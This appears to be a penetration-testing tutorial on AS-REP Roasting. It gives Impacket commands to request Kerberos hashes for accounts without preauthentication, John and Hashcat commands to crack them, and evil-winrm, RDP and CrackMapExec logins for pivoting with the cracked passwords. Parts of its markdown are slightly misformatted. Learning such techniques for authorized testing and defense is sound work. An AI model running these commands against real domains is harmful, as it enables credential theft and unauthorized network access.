# AS-REP Roasting

## 📖 Concept
AS-REP (Authentication Service Response) Roasting is a Kerberos attack that targets user accounts configured with the "Do not require Kerberos preauthentication" setting. 

Normally, when a user requests a Ticket Granting Ticket (TGT), they must prove their identity via preauthentication (using their password hash to encrypt a timestamp). If preauthentication is disabled, the Domain Controller returns the TGT (encrypted with the user's hash) to *anyone* who asks for it. An attacker can request this ticket and crack the hash offline to recover the plaintext password.

## 🎯 Prerequisites
- A Domain Controller (DC) with an account that has preauthentication disabled.
- Network access to the DC (TCP/UDP 88 - Kerberos).
- Impacket suite installed on the attacker machine.
- A cracking tool (Hashcat or John the Ripper).

---

## 🛠️ Step-by-Step Execution

### 1. Identify Vulnerable Accounts (Blind)
If you have valid credentials, you can enumerate the domain to find vulnerable users using Impacket:
```bash
GetNPUsers.py 'DOMAIN.LOCAL/Username:Password' -dc-ip <DC_IP> -request
```
(If you don't have credentials, you can check this manually in ADUC, or use tools like Windapsearch or BloodHound if you have a foothold).

2. Extract the Hash (Unauthenticated)
If you have a list of users, you can attempt to roast all of them without any valid credentials.
Create a file with usernames (one per line) and run:

```bash
GetNPUsers.py 'DOMAIN.LOCAL/' -dc-ip <DC_IP> -usersfile users.txt -no-pass -request -outputfile asrep_hash.txt -format john
```
(Note: The trailing slash in 'DOMAIN.LOCAL/' and the positional argument structure are mandatory).

3. Crack the Hash
The output hash begins with $krb5asrep$23$. Move it to your cracking rig.
Using John the Ripper:

```bash
john --format=krb5asrep --wordlist=/usr/share/wordlists/rockyou.txt asrep_hash.txt
Using Hashcat (Mode 18200):
```

```bash
hashcat -m 18200 asrep_hash.txt /usr/share/wordlists/rockyou.txt
```
4. Verify and Pivot
Once cracked, use the plaintext password to authenticate:
```bash
SMB/WinRM: evil-winrm -i <TARGET_IP> -u <USER> -p '<PASSWORD>'

RDP: xfreerdp /u:<USER> /d:DOMAIN.LOCAL /p:'<PASSWORD>' /v:<TARGET_IP> /cert:ignore

CrackMapExec: crackmapexec smb <TARGET_IP> -u <USER> -p '<PASSWORD>' -d DOMAIN.LOCAL
```
